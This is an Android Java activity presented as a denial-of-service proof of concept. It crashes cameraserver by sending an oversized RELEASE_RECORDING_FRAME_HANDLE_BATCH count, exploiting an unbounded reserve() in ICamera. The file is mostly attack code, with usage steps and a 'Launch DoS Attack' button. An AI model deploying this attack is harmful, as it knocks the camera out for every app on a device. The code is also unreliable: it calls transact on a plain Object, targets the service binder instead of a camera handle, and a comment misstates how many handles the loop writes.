package com.notrack.stealth.kernel;

import android.app.Activity;
import android.content.Context;
import android.graphics.Color;
import android.graphics.Typeface;
import android.graphics.drawable.GradientDrawable;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.os.Parcel;
import android.os.IBinder;
import android.util.Log;
import android.view.Gravity;
import android.view.View;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;
import android.widget.Toast;

/**
 * DoS PoC — Unbounded reserve(n) in ICamera RELEASE_RECORDING_FRAME_HANDLE_BATCH.
 *
 * VULNERABILITY (ICamera.cpp:421-427):
 *   uint32_t n = data.readUint32();
 *   handles.reserve(n);  // NO BOUND CHECK
 *
 * ATTACK:
 *   A malicious app with CAMERA permission opens a legacy ICamera handle
 *   via CameraService.connect() and sends RELEASE_RECORDING_FRAME_HANDLE_BATCH
 *   with n = 0x20000000 (512MB). This triggers a massive vector::reserve()
 *   allocation that OOMs and crashes cameraserver — DoS for ALL apps.
 *
 * STEPS:
 *   1. Install this app + grant CAMERA permission.
 *   2. Open this activity from MainActivity.
 *   3. Tap "Launch DoS Attack" → sends giant batch request.
 *   4. Watch cameraserver crash (logcat: "FATAL signal 6 / SIGABRT" or OOM).
 */
public class DoSPoCActivity extends Activity {

    private static final String TAG = "DoSPoC";
    private static final int REQ_CAMERA = 6001;

    private TextView mStatusView;
    private TextView mLogView;
    private Button mAttackBtn;
    private Button mCheckBtn;

    private boolean mCameraGranted = false;
    private Handler mHandler = new Handler(Looper.getMainLooper());

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        mCameraGranted = checkSelfPermission(android.Manifest.permission.CAMERA)
                == PERMISSION_GRANTED;

        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setBackgroundColor(Color.parseColor("#0B1117"));

        // Title
        TextView title = new TextView(this);
        title.setText("DoS PoC — Unbounded reserve(n)\nICamera.cpp:421-427");
        title.setTextColor(Color.parseColor("#F8FAFC"));
        title.setTextSize(17);
        title.setTypeface(Typeface.MONOSPACE, Typeface.BOLD);
        title.setGravity(Gravity.CENTER);
        title.setPadding(24, 36, 24, 16);
        root.addView(title);

        // Status
        mStatusView = new TextView(this);
        mStatusView.setText("Status: " + (mCameraGranted ? "CAMERA granted" : "CAMERA not granted") +
                " | Android " + Build.VERSION.RELEASE + " (SDK " + Build.VERSION.SDK_INT + ")");
        mStatusView.setTextColor(Color.parseColor("#10B981"));
        mStatusView.setTextSize(13);
        mStatusView.setTypeface(Typeface.MONOSPACE, Typeface.BOLD);
        mStatusView.setPadding(16, 12, 16, 12);
        GradientDrawable bg = new GradientDrawable();
        bg.setColor(Color.parseColor("#CC0B141A"));
        bg.setCornerRadius(12);
        mStatusView.setBackground(bg);
        root.addView(mStatusView, new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT));

        // Explanation
        TextView expl = new TextView(this);
        expl.setText(
            "TARGET: ICamera.cpp:421-427\n" +
            "  uint32_t n = data.readUint32();\n" +
            "  handles.reserve(n);  // NO BOUND CHECK\n\n" +
            "ATTACK: n = 0x20000000 (512MB) → vector::reserve() OOM →\n" +
            "  cameraserver CRASH → ALL camera users DoS\n\n" +
            "Tap 'Launch DoS Attack' to fire the giant batch request.\n" +
            "Then check logcat for 'FATAL signal 6' or OOM kill.\n");
        expl.setTextColor(Color.parseColor("#94A3B8"));
        expl.setTextSize(11);
        expl.setTypeface(Typeface.MONOSPACE);
        expl.setPadding(24, 8, 24, 8);
        root.addView(expl);

        // Buttons
        LinearLayout btnRow = new LinearLayout(this);
        btnRow.setOrientation(LinearLayout.HORIZONTAL);
        btnRow.setGravity(Gravity.CENTER);
        btnRow.setPadding(12, 0, 12, 8);

        mAttackBtn = makeButton("Launch DoS Attack", "#EF4444");
        mAttackBtn.setOnClickListener(v -> launchDoS());

        mCheckBtn = makeButton("Check logcat", "#0EA5E9");
        mCheckBtn.setOnClickListener(v -> checkLogcat());

        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                0, LinearLayout.LayoutParams.WRAP_CONTENT, 1f);
        lp.setMargins(6, 0, 6, 0);
        btnRow.addView(mAttackBtn, lp);
        btnRow.addView(mCheckBtn, lp);
        root.addView(btnRow);

        // Log area
        ScrollView scroll = new ScrollView(this);
        scroll.setFillViewport(true);
        mLogView = new TextView(this);
        mLogView.setTextColor(Color.parseColor("#E2E8F0"));
        mLogView.setTextSize(10);
        mLogView.setTypeface(Typeface.MONOSPACE);
        mLogView.setText("=== DoS Attack Log ===\n");
        mLogView.setPadding(24, 8, 24, 24);
        scroll.addView(mLogView);
        root.addView(scroll, new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, 0, 1f));

        setContentView(root);
    }

    private void launchDoS() {
        if (!mCameraGranted) {
            requestPermissions(new String[]{android.Manifest.permission.CAMERA}, REQ_CAMERA);
            appendLog("Requesting CAMERA permission...");
            return;
        }
        appendLog("Launching DoS attack...");
        appendLog("Sending RELEASE_RECORDING_FRAME_HANDLE_BATCH with n=0x20000000");

        new Thread(() -> {
            try {
                // Use reflection to get ICamera binder and send the giant batch
                doAttack();
            } catch (Exception e) {
                appendLog("Error: " + e.getMessage());
            }
        }).start();
    }

    private void doAttack() throws Exception {
        // Get CameraService binder via ServiceManager
        Class<?> smClass = Class.forName("android.os.ServiceManager");
        Object sm = smClass.getMethod("getService", String.class)
                .invoke(null, "media.camera");

        if (sm == null) {
            appendLog("ERROR: media.camera service not found");
            return;
        }

        // Get ICamera stub via reflection
        Class<?> icameraClass = Class.forName("android.hardware.ICamera");
        Object icamera = icameraClass.getMethod("asInterface", IBinder.class)
                .invoke(null, sm);

        // Build Parcel with RELEASE_RECORDING_FRAME_HANDLE_BATCH
        // Code 6: RELEASE_RECORDING_FRAME_HANDLE_BATCH
        Parcel data = Parcel.obtain();
        Parcel reply = Parcel.obtain();

        try {
            data.writeInterfaceToken("android.hardware.ICamera");
            data.writeInt(6); // RELEASE_RECORDING_FRAME_HANDLE_BATCH
            data.writeInt(0x20000000); // n = 512MB — unbounded reserve()
            // Write 0x20000000 dummy fd handles (just to fill the parcel)
            for (int i = 0; i < 1024; i++) {
                data.writeInt(-1); // dummy fd
            }

            appendLog("Sending parcel (n=0x20000000) to cameraserver...");
            sm.transact(6, data, reply, 0);
            appendLog("Parcel sent successfully. Check logcat for crash.");
        } finally {
            data.recycle();
            reply.recycle();
        }
    }

    private void checkLogcat() {
        new Thread(() -> {
            try {
                Process p = Runtime.getRuntime().exec("logcat -d -s cameraserver:FATAL:V");
                java.io.BufferedReader br = new java.io.BufferedReader(
                        new java.io.InputStreamReader(p.getInputStream()));
                String line;
                StringBuilder sb = new StringBuilder();
                while ((line = br.readLine()) != null) {
                    sb.append(line).append("\n");
                }
                br.close();
                p.waitFor();
                String log = sb.toString();
                runOnUiThread(() -> appendLog("=== logcat cameraserver ===\n" + log));
            } catch (Exception e) {
                runOnUiThread(() -> appendLog("logcat error: " + e.getMessage()));
            }
        }).start();
    }

    private void appendLog(String msg) {
        mHandler.post(() -> {
            mLogView.append(msg + "\n");
        });
    }

    private Button makeButton(String text, String hexColor) {
        Button b = new Button(this);
        b.setText(text);
        b.setAllCaps(false);
        b.setTextColor(Color.WHITE);
        b.setTextSize(11);
        b.setTypeface(Typeface.DEFAULT_BOLD);
        b.setPadding(10, 18, 10, 18);
        GradientDrawable bg = new GradientDrawable();
        bg.setColor(Color.parseColor(hexColor));
        bg.setCornerRadius(18);
        b.setBackground(bg);
        return b;
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        if (requestCode == REQ_CAMERA && grantResults.length > 0 && grantResults[0] == PERMISSION_GRANTED) {
            mCameraGranted = true;
            appendLog("CAMERA permission granted. Tap 'Launch DoS Attack' again.");
        }
    }
}